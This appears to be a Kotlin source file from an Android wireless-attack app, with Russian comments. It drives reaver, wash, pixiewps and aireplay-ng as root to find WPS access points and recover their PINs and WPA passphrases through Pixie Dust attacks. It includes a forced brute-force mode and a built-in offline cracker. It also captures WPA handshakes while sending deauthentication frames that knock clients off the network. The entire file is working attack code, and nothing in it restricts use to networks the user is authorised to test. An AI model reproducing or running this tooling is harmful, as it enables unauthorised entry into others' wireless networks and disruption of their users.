package com.example.wps

import com.example.BinaryExtractor
import com.example.DiagnosticLogger
import com.example.ScannedWifiNetwork
import com.example.ShellExecutor
import com.example.ToolLocation
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.delay
import kotlinx.coroutines.withContext

/** Вариант атаки Pixie Dust: обычный (`reaver -K 1`) или force (`pixiewps --force`). */
enum class PixieAttackMode(val label: String) {
  DUST("Pixie Dust"),
  FORCE("Pixie Dust Force"),
}

/** WPS-точка доступа из wyда `wash`. */
data class WpsAccessPoint(
  val bssid: String,
  val ssid: String,
  val channel: Int?,
  val rssiDbm: Int?,
  val wpsVersion: String,
  val locked: Boolean,
  val vendor: String,
  /** Защита из системного скана Android (WPA2, WPA3…), если wash её не даёт. */
  val securityLabel: String = "",
  /** Точка найдена системным сканом Android, а не wash. */
  val fromSystemScan: Boolean = false,
) {
  val displayName: String get() = ssid.ifBlank { "(скрытая)" }
}

/** Сеть из системного скана Android как кандидат для WPS-атаки. */
fun ScannedWifiNetwork.toWpsAccessPoint(): WpsAccessPoint = WpsAccessPoint(
  bssid = bssid,
  ssid = if (isHiddenSsid) "" else ssid,
  channel = channel,
  rssiDbm = rssiDbm,
  wpsVersion = if (hasWps) "WPS" else "?",
  locked = false,
  vendor = "",
  securityLabel = encryption.label,
  fromSystemScan = true,
)

/** Набор WPS-утилит и подробности их поиска. */
data class WpsToolSet(
  val wash: ToolLocation? = null,
  val reaver: ToolLocation? = null,
  val pixiewps: ToolLocation? = null,
  val aircrack: ToolLocation? = null,
  /** wifite — внешний Python-скрипт (Termux / NetHunter), в APK его нет. */
  val wifite: ToolLocation? = null,
  val washDetail: String = "",
  val reaverDetail: String = "",
  val pixiewpsDetail: String = "",
  val aircrackDetail: String = "",
  val wifiteDetail: String = "",
  /** Встроенное Linux-окружение (Alpine) распаковано и готово. */
  val linuxReady: Boolean = false,
) {
  val canScan: Boolean get() = wash?.let { it.isAvailable && it.missingSharedLib.isNullOrBlank() } == true
  val canAttack: Boolean get() = reaver?.let { it.isAvailable && it.missingSharedLib.isNullOrBlank() } == true
  val hasPixiewps: Boolean get() = pixiewps?.let { it.isAvailable && it.missingSharedLib.isNullOrBlank() } == true
  val canCrack: Boolean get() = aircrack?.let { it.isAvailable && it.missingSharedLib.isNullOrBlank() } == true
  val hasWifite: Boolean
    get() = linuxReady || wifite?.let { it.isAvailable && it.missingSharedLib.isNullOrBlank() } == true

  /** Короткая метка источника wifite. */
  val wifiteSourceLabel: String?
    get() = if (linuxReady) "Alpine" else wifite?.sourceLabel
}

data class WpsScanResult(
  val accessPoints: List<WpsAccessPoint>,
  val rawOutput: String,
  val message: String,
)

/**
 * Результат Pixie Dust.
 * engine = reaver | native | reaver+native
 */
data class PixieAttackResult(
  val success: Boolean,
  val pin: String?,
  val psk: String?,
  val ssid: String?,
  val message: String,
  val rawOutput: String,
  val engine: String,
  val elapsedMs: Long,
)

/**
 * Обёртка над reaver / wash / pixiewps:
 *  - поиск бинарников (jniLibs -> assets -> системные пути);
 *  - скан WPS-точек через `wash -i <iface>`;
 *  - атака `reaver -K 1` (Pixie Dust) с разбором PIN/PSK;
 *  - резервный офлайн-расчёт встроенным [PixieDustEngine] по данным, которые
 *    reaver печатает в `-vvv` (аргументы pixiewps), если внешний pixiewps недоступен.
 */
class WpsAttackManager(
  private val shellExecutor: ShellExecutor,
  private val binaryExtractor: BinaryExtractor,
) {
  private val engine = PixieDustEngine()

  companion object {
    private val BSSID_REGEX = Regex("^([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}$")
    private val PIN_REGEXES = listOf(
      Regex("""WPS\s*PIN[^0-9]{0,8}([0-9]{8})""", RegexOption.IGNORE_CASE),
      Regex("""WPS\s*PIN[^0-9]{0,12}([0-9]{4}\s?[0-9]{3}[0-9]?)""", RegexOption.IGNORE_CASE),
      Regex("""pin[\s:='"]+([0-9]{8})""", RegexOption.IGNORE_CASE),
      Regex("""setting pin to\s+['"]?([0-9]{8})""", RegexOption.IGNORE_CASE),
    )
    private val PSK_REGEXES = listOf(
      Regex("""WPA[\s-]*PSK\s*[:=]\s*['"]([^'"]+)['"]""", RegexOption.IGNORE_CASE),
      Regex("""WPA[\s-]*PSK\s*[:=]\s*(\S+)""", RegexOption.IGNORE_CASE),
      Regex("""network\s*key\s*[:=]\s*['"]([^'"]+)['"]""", RegexOption.IGNORE_CASE),
    )
    private val SSID_REGEXES = listOf(
      Regex("""(?:AP\s*SSID|SSID)\s*[:=]\s*['"]([^'"]*)['"]""", RegexOption.IGNORE_CASE),
      Regex("""(?:AP\s*SSID|SSID)\s*[:=]\s*(\S.*)$""", setOf(RegexOption.IGNORE_CASE, RegexOption.MULTILINE)),
    )
  }

  suspend fun resolveTools(): WpsToolSet = withContext(Dispatchers.IO) {
    val wash = binaryExtractor.resolveWash(shellExecutor)
    val reaver = binaryExtractor.resolveReaver(shellExecutor)
    val pixiewps = binaryExtractor.resolvePixiewps(shellExecutor)
    val aircrack = binaryExtractor.resolveAircrack(shellExecutor)
    val wifite = shellExecutor.findTool("wifite")
    WpsToolSet(
      wash = wash.toolLocation,
      reaver = reaver.toolLocation,
      pixiewps = pixiewps.toolLocation,
      aircrack = aircrack.toolLocation,
      wifite = wifite.takeIf { it.isAvailable },
      washDetail = wash.detailMessage,
      reaverDetail = reaver.detailMessage,
      pixiewpsDetail = pixiewps.detailMessage,
      aircrackDetail = aircrack.detailMessage,
      wifiteDetail = if (wifite.isAvailable) {
        "Найден wifite (${wifite.sourceLabel}): ${wifite.path}"
      } else {
        "wifite не найден. wifite — это Python-скрипт: в APK его нет. " +
          "Установите его в Termux: pkg install wifite (или в NetHunter chroot)."
      },
    )
  }

  /** Скан WPS-точек. Требует monitor mode и свободный интерфейс. */
  suspend fun scanAccessPoints(
    iface: String,
    timeoutSeconds: Int = 22,
    logger: DiagnosticLogger? = null,
    onLine: (String) -> Unit = {},
  ): WpsScanResult = withContext(Dispatchers.IO) {
    val tools = resolveTools()
    val wash = tools.wash
    if (!tools.canScan || wash == null) {
      return@withContext WpsScanResult(
        emptyList(),
        "",
        "wash не найден. ${tools.washDetail}",
      )
    }

    val attempts = listOf(
      wash.formatInvocation("-i \"$iface\" -F", timeoutSeconds = timeoutSeconds),
      wash.formatInvocation("-i \"$iface\"", timeoutSeconds = timeoutSeconds),
    )
    var raw = ""
    var lastError = ""
    for ((index, cmd) in attempts.withIndex()) {
      logger?.logBefore("Сканирование WPS через wash (попытка ${index + 1}): $cmd")
      val res = shellExecutor.executeRoot(cmd, timeoutMs = timeoutSeconds * 1000L + 2_000L)
      logger?.logAfter(res, stepLabel = "WPS: скан")
      raw = listOf(res.stdout, res.stderr).filter { it.isNotBlank() }.joinToString("\n")
      onLine("$ $cmd")
      raw.lineSequence().filter { it.isNotBlank() }.forEach(onLine)

      val parsed = parseWashOutput(res.stdout)
      if (parsed.isNotEmpty()) {
        return@withContext WpsScanResult(
          parsed,
          raw,
          "Найдено WPS-точек: ${parsed.size}",
        )
      }
      lastError = res.stderr.ifBlank { res.stdout }.trim()
      val optionError = lastError.contains("invalid option", ignoreCase = true) ||
        lastError.contains("unknown option", ignoreCase = true) ||
        lastError.contains("unrecognized", ignoreCase = true)
      if (!optionError) break
    }

    WpsScanResult(
      emptyList(),
      raw,
      if (lastError.isBlank()) {
        "WPS-точки не найдены (AP могут не поддерживать WPS или не отвечать)."
      } else {
        "wash завершился без списка: ${lastError.take(300)}"
      },
    )
  }

  /**
   * Запуск Pixie Dust через reaver (`-K 1`). Требует monitor mode и зафиксированный канал.
   * Если reaver не вернул PIN, а в логе есть аргументы pixiewps, PIN считается встроенным движком.
   */
  suspend fun runPixieDust(
    iface: String,
    bssid: String,
    channel: Int?,
    timeoutSeconds: Int = 150,
    mode: PixieAttackMode = PixieAttackMode.DUST,
    ignoreLocks: Boolean = false,
    logger: DiagnosticLogger? = null,
    onLine: (String) -> Unit = {},
    isCancelled: () -> Boolean = { false },
  ): PixieAttackResult = withContext(Dispatchers.IO) {
    val started = System.currentTimeMillis()
    val tools = resolveTools()
    val reaver = tools.reaver
    if (!tools.canAttack || reaver == null) {
      return@withContext PixieAttackResult(
        success = false,
        pin = null,
        psk = null,
        ssid = null,
        message = "reaver не найден. ${tools.reaverDetail}",
        rawOutput = "",
        engine = "none",
        elapsedMs = System.currentTimeMillis() - started,
      )
    }
    if (!BSSID_REGEX.matches(bssid)) {
      return@withContext PixieAttackResult(
        false,
        null,
        null,
        null,
        "Некорректный BSSID: $bssid",
        "",
        "none",
        System.currentTimeMillis() - started,
      )
    }

    val args = buildString {
      append("-i \"$iface\" -b \"$bssid\" ")
      if (channel != null && channel > 0) append("-c $channel ")
      // reaver ждёт значение у -K: именно "1" включает Pixie Dust.
      // Без значения ("-K -N") reaver читает -N как аргумент -K, и атака не стартует.
      append("-K 1 -N -vvv")
      if (ignoreLocks) append(" -L")
    }
    // reaver запускает pixiewps по имени: добавляем каталоги бинарников в PATH.
    val pathDirs = listOfNotNull(
      reaver.path?.substringBeforeLast('/', ""),
      tools.pixiewps?.path?.substringBeforeLast('/', ""),
    ).filter { it.isNotBlank() }.distinct()
    val prefix = buildString {
      append("cd /data/local/tmp 2>/dev/null; ")
      if (pathDirs.isNotEmpty()) {
        append("export PATH=\"")
        append((pathDirs + "\$PATH").joinToString(":"))
        append("\"; ")
      }
    }
    val cmd = prefix + reaver.formatInvocation(args, timeoutSeconds = timeoutSeconds)
    logger?.logBefore("Запуск Pixie Dust (reaver -K 1) на $bssid: $cmd")
    onLine("$ $cmd")

    val res = try {
      shellExecutor.executeRoot(cmd, timeoutMs = timeoutSeconds * 1000L + 5_000L)
    } finally {
      shellExecutor.executeRoot(
        "pkill -INT -f reaver 2>/dev/null || true; pkill -INT -f 'reaver.*-K 1' 2>/dev/null || true",
        timeoutMs = 2_000L,
      )
    }
    logger?.logAfter(res, stepLabel = "WPS: Pixie Dust")
    val raw = listOf(res.stdout, res.stderr).filter { it.isNotBlank() }.joinToString("\n")
    raw.lineSequence().filter { it.isNotBlank() }.forEach(onLine)

    val parsed = parseReaverOutput(raw)
    if (parsed.pin != null) {
      return@withContext PixieAttackResult(
        success = true,
        pin = parsed.pin,
        psk = parsed.psk,
        ssid = parsed.ssid,
        message = buildString {
          append("PIN найден reaver -K 1 за ")
          append((System.currentTimeMillis() - started) / 1000)
          append(" с")
          if (parsed.psk != null) append(", WPA-PSK получен из M7")
          append(".")
        },
        rawOutput = raw,
        engine = "reaver",
        elapsedMs = System.currentTimeMillis() - started,
      )
    }

    if (isCancelled()) {
      return@withContext PixieAttackResult(
        false,
        null,
        null,
        null,
        "Атака отменена.",
        raw,
        "reaver",
        System.currentTimeMillis() - started,
      )
    }

    // Резервный офлайн-расчёт: reaver -vvv печатает аргументы для pixiewps.
    val handshake = parsePixiewpsCommand(raw)
    if (handshake != null && mode == PixieAttackMode.FORCE) {
      val forced = runPixiewpsForce(handshake, tools, onLine, logger)
      if (forced?.pin != null) {
        return@withContext PixieAttackResult(
          success = true,
          pin = forced.pin,
          psk = forced.psk,
          ssid = forced.ssid,
          message = "PIN найден pixiewps --force за ${(System.currentTimeMillis() - started) / 1000} с.",
          rawOutput = raw,
          engine = "pixiewps --force",
          elapsedMs = System.currentTimeMillis() - started,
        )
      }
    }
    if (handshake != null) {
      onLine("[native] Данные рукопожатия найдены в логе reaver, запуск встроенного движка pixiewps")
      val outcome = try {
        engine.crack(handshake, onProgress = onLine, isCancelled = isCancelled)
      } catch (e: PixieCancelledException) {
        null
      } catch (e: Exception) {
        onLine("[native] Ошибка: ${e.message ?: e::class.java.simpleName}")
        null
      }
      when (outcome) {
        is PixieOutcome.Found -> {
          val r = outcome.result
          return@withContext PixieAttackResult(
            success = true,
            pin = r.pin,
            psk = r.psk,
            ssid = r.ssid,
            message = "PIN найден встроенным движком (${r.mode.label}) за ${r.elapsedMs} мс.",
            rawOutput = raw,
            engine = "native",
            elapsedMs = System.currentTimeMillis() - started,
          )
        }
        is PixieOutcome.NotFound -> onLine("[native] ${outcome.message}")
        is PixieOutcome.Error -> onLine("[native] ${outcome.message}")
        null -> Unit
      }
    }

    val failure = buildFailureMessage(raw, tools, res.exitCode)
    PixieAttackResult(
      success = false,
      pin = null,
      psk = parsed.psk,
      ssid = parsed.ssid,
      message = if (mode == PixieAttackMode.FORCE && !failure.isEmpty()) "$failure Режим force тоже не дал PIN." else failure,
      rawOutput = raw,
      engine = "reaver",
      elapsedMs = System.currentTimeMillis() - started,
    )
  }

  /**
   * Захват WPA-рукопожатия выбранной сети в .cap: tcpdump пишет кадры,
   * aireplay-ng отправляет деаутентификацию, чтобы клиент заново начал 4-way handshake.
   * Возвращает путь к файлу или null, если кадров нет.
   */
  suspend fun captureHandshake(
    scope: CoroutineScope,
    iface: String,
    bssid: String,
    channel: Int?,
    durationSeconds: Int = 25,
    logger: DiagnosticLogger? = null,
    onLine: (String) -> Unit = {},
  ): String? = withContext(Dispatchers.IO) {
    if (!BSSID_REGEX.matches(bssid)) {
      onLine("[aircrack] Некорректный BSSID: $bssid")
      return@withContext null
    }
    val tcpdump = shellExecutor.findTool("tcpdump")
    if (!tcpdump.isAvailable) {
      onLine("[aircrack] tcpdump не найден — захват рукопожатия невозможен.")
      return@withContext null
    }
    val iw = shellExecutor.findTool("iw")
    if (channel != null && channel > 0 && iw.isAvailable) {
      shellExecutor.executeRoot(
        iw.formatInvocation("dev $iface set channel $channel"),
        timeoutMs = 2_000L,
      )
    }
    val aireplay = binaryExtractor.resolveAireplay(shellExecutor).toolLocation
    val capPath = "/data/local/tmp/wm_cap_${bssid.replace(":", "")}_${System.currentTimeMillis()}.cap"
    shellExecutor.executeRoot("rm -f \"$capPath\"", timeoutMs = 2_000L)

    val captureCmd = tcpdump.formatInvocation("-i \"$iface\" -n -e -s 0 -U -w \"$capPath\"")
    logger?.logBefore("Захват рукопожатия: $captureCmd")
    onLine("[aircrack] Захват рукопожатия: $captureCmd")
    val handle = shellExecutor.startStreamingRoot(
      scope = scope,
      command = captureCmd,
      onStdoutLine = {},
      onStderrLine = { err -> if (err.isNotBlank()) onLine("[aircrack] $err") },
    )
    try {
      delay(1_500L)
      var elapsedMs = 1_500L
      var bursts = 0
      while (elapsedMs < durationSeconds * 1000L) {
        if (aireplay != null && bursts < 4) {
          onLine("[aircrack] Деаутентификация $bssid (попытка ${bursts + 1})")
          val res = shellExecutor.executeRoot(
            aireplay.formatInvocation(
              "-0 4 -a \"$bssid\" --ignore-negative-one \"$iface\"",
              timeoutSeconds = 12,
            ),
            timeoutMs = 15_000L,
          )
          logger?.logAfter(res, stepLabel = "aircrack: деаут")
        }
        bursts++
        delay(5_000L)
        elapsedMs += 5_000L
      }
    } finally {
      handle.stop()
    }

    val size = shellExecutor.executeRoot("stat -c %s \"$capPath\" 2>/dev/null", timeoutMs = 2_000L)
      .stdout.trim().toLongOrNull() ?: 0L
    onLine("[aircrack] Файл: $capPath ($size байт)")
    if (size <= 24L) {
      onLine("[aircrack] В файле нет кадров: проверьте канал и monitor mode.")
      return@withContext null
    }
    capPath
  }

  // ------------------------------------------------------------------ парсеры

  fun parseWashOutput(output: String): List<WpsAccessPoint> {
    val result = mutableListOf<WpsAccessPoint>()
    for (rawLine in output.lineSequence()) {
      val line = rawLine.trim()
      if (line.isEmpty()) continue
      val tokens = line.split(Regex("\\s+"))
      if (tokens.size < 5) continue
      if (!BSSID_REGEX.matches(tokens[0])) continue
      val channel = tokens[1].toIntOrNull() ?: continue
      val rssi = tokens[2].toIntOrNull()
      val wps = tokens[3]
      val locked = tokens[4].equals("Yes", ignoreCase = true) ||
        tokens[4].equals("Locked", ignoreCase = true)
      val rest = tokens.drop(5)
      val vendor = rest.firstOrNull().orEmpty()
      val ssid = rest.drop(1).joinToString(" ")
      result += WpsAccessPoint(
        bssid = tokens[0].uppercase(),
        ssid = ssid,
        channel = channel,
        rssiDbm = rssi,
        wpsVersion = wps,
        locked = locked,
        vendor = vendor,
      )
    }
    return result.distinctBy { it.bssid }
  }

  private data class ForceRun(val pin: String?, val psk: String?, val ssid: String?)

  /**
   * Полный перебор даты: `pixiewps ... --mode 3 --force` по данным из лога reaver.
   * Возвращает null, если бинарник pixiewps недоступен.
   */
  private suspend fun runPixiewpsForce(
    handshake: WpsHandshake,
    tools: WpsToolSet,
    onLine: (String) -> Unit,
    logger: DiagnosticLogger?,
    timeoutSeconds: Int = 180,
  ): ForceRun? {
    val pixiewps = tools.pixiewps
    if (!tools.hasPixiewps || pixiewps == null) {
      onLine("[force] pixiewps не найден: ${tools.pixiewpsDetail}")
      return null
    }
    val args = buildString {
      append("-e ${handshake.pkeHex} -n ${handshake.eNonceHex}")
      append(" -s ${handshake.eHash1Hex} -z ${handshake.eHash2Hex}")
      val authKey = handshake.authKeyHex
      if (!authKey.isNullOrBlank()) {
        append(" -a $authKey")
      } else {
        append(" -r ${handshake.pkrHex} -m ${handshake.rNonceHex} -b ${handshake.bssidHex}")
      }
      handshake.m5EncHex?.let { append(" -5 $it") }
      handshake.m7EncHex?.let { append(" -7 $it") }
      append(" --mode 3 --force")
    }
    val cmd = pixiewps.formatInvocation(args, timeoutSeconds = timeoutSeconds)
    logger?.logBefore("Запуск pixiewps --force: $cmd")
    onLine("$ $cmd")
    val res = shellExecutor.executeRoot(cmd, timeoutMs = timeoutSeconds * 1000L + 5_000L)
    logger?.logAfter(res, stepLabel = "WPS: Pixie Dust Force")
    val raw = listOf(res.stdout, res.stderr).filter { it.isNotBlank() }.joinToString("\n")
    raw.lineSequence().filter { it.isNotBlank() }.forEach(onLine)
    val parsed = parseReaverOutput(raw)
    return ForceRun(parsed.pin, parsed.psk, parsed.ssid)
  }

  data class ParsedReaverOutput(val pin: String?, val psk: String?, val ssid: String?)

  fun parseReaverOutput(output: String): ParsedReaverOutput {
    val pin = PIN_REGEXES.asSequence()
      .mapNotNull { it.find(output)?.groupValues?.getOrNull(1) }
      .map { it.replace(" ", "") }
      .firstOrNull { it.length == 8 && it.all(Char::isDigit) }
    val psk = PSK_REGEXES.asSequence()
      .mapNotNull { it.find(output)?.groupValues?.getOrNull(1) }
      .map { it.trim() }
      .firstOrNull { it.isNotEmpty() }
    val ssid = SSID_REGEXES.asSequence()
      .mapNotNull { it.find(output)?.groupValues?.getOrNull(1) }
      .map { it.trim() }
      .firstOrNull { it.isNotEmpty() }
    return ParsedReaverOutput(pin, psk, ssid)
  }

  /** Ищет в логе вызов pixiewps и собирает из него [WpsHandshake]. */
  fun parsePixiewpsCommand(output: String): WpsHandshake? {
    val line = output.lineSequence().firstOrNull { it.contains("pixiewps", ignoreCase = true) } ?: return null
    val tokens = line.replace("\"", " ").split(Regex("\\s+")).filter { it.isNotEmpty() }
    val values = mutableMapOf<String, String>()
    var smallDh = false
    var index = 0
    while (index < tokens.size) {
      val token = tokens[index]
      val (key, inlineValue) = when {
        token.startsWith("--") && token.contains("=") -> token.substringBefore("=") to token.substringAfter("=")
        token.startsWith("-") && token.length == 2 && token[1].isLetter() -> token to null
        else -> {
          index++
          continue
        }
      }
      val value = inlineValue ?: tokens.getOrNull(index + 1)
      if (key == "-S" || key == "--dh-small") {
        smallDh = true
      } else if (value != null && !value.startsWith("-")) {
        values[key] = value
        values[longName(key)] = value
        index++
      }
      index++
    }

    fun pick(vararg keys: String): String? = keys.firstNotNullOfOrNull { values[it] }

    val pke = pick("-e", "--pke") ?: return null
    val pkr = pick("-r", "--pkr")
    val hash1 = pick("-s", "--e-hash1") ?: return null
    val hash2 = pick("-z", "--e-hash2") ?: return null
    val enonce = pick("-n", "--e-nonce") ?: return null
    val rnonce = pick("-m", "--r-nonce")
    val bssid = pick("-b", "--e-bssid", "--bssid")
    val authKey = pick("-a", "--authkey")

    // Без AuthKey нужны R-Nonce и BSSID для вычисления сессионного ключа.
    // С AuthKey они не используются (reaver их и не печатает) — подставляем нули.
    val resolvedPkr = pkr ?: if (smallDh) "00".repeat(191) + "02" else return null
    val resolvedRNonce = rnonce ?: if (authKey != null) "00".repeat(16) else return null
    val resolvedBssid = bssid ?: if (authKey != null) "00".repeat(6) else return null

    return WpsHandshake(
      pkeHex = pke,
      pkrHex = resolvedPkr,
      eHash1Hex = hash1,
      eHash2Hex = hash2,
      eNonceHex = enonce,
      rNonceHex = resolvedRNonce,
      bssidHex = resolvedBssid,
      authKeyHex = authKey,
      m5EncHex = pick("-5", "--m5-enc"),
      m7EncHex = pick("-7", "--m7-enc"),
    )
  }

  private fun longName(short: String): String = when (short) {
    "-e" -> "--pke"
    "-r" -> "--pkr"
    "-s" -> "--e-hash1"
    "-z" -> "--e-hash2"
    "-a" -> "--authkey"
    "-n" -> "--e-nonce"
    "-m" -> "--r-nonce"
    "-b" -> "--e-bssid"
    "-5" -> "--m5-enc"
    "-7" -> "--m7-enc"
    else -> short
  }

  private fun buildFailureMessage(raw: String, tools: WpsToolSet, exitCode: Int): String {
    val lower = raw.lowercase()
    return when {
      lower.contains("pixiewps") && (lower.contains("not found") || lower.contains("no such file")) ->
        "reaver не смог запустить pixiewps. ${tools.pixiewpsDetail} Встроенный движок тоже не дал PIN."
      lower.contains("no such file") || lower.contains("permission denied") ->
        "Ошибка запуска reaver (exit=$exitCode). Проверьте LD_LIBRARY_PATH и права 0755."
      lower.contains("wps lock") || lower.contains("locked") ->
        "Точка заблокировала WPS после неудачных попыток. Подождите и повторите."
      lower.contains("timeout") || lower.contains("timed out") ->
        "Таймаут: точка не ответила на WPS-обмен (exit=$exitCode)."
      lower.contains("pin not found") || lower.contains("pixie dust") ->
        "Pixie Dust не дал PIN: PRNG точки не уязвим или данных не хватает. Попробуйте режим «lock+» (reaver -L) или обычный перебор PIN."
      else ->
        "PIN не найден (exit=$exitCode). Смотрите лог reaver ниже."
    }
  }
}
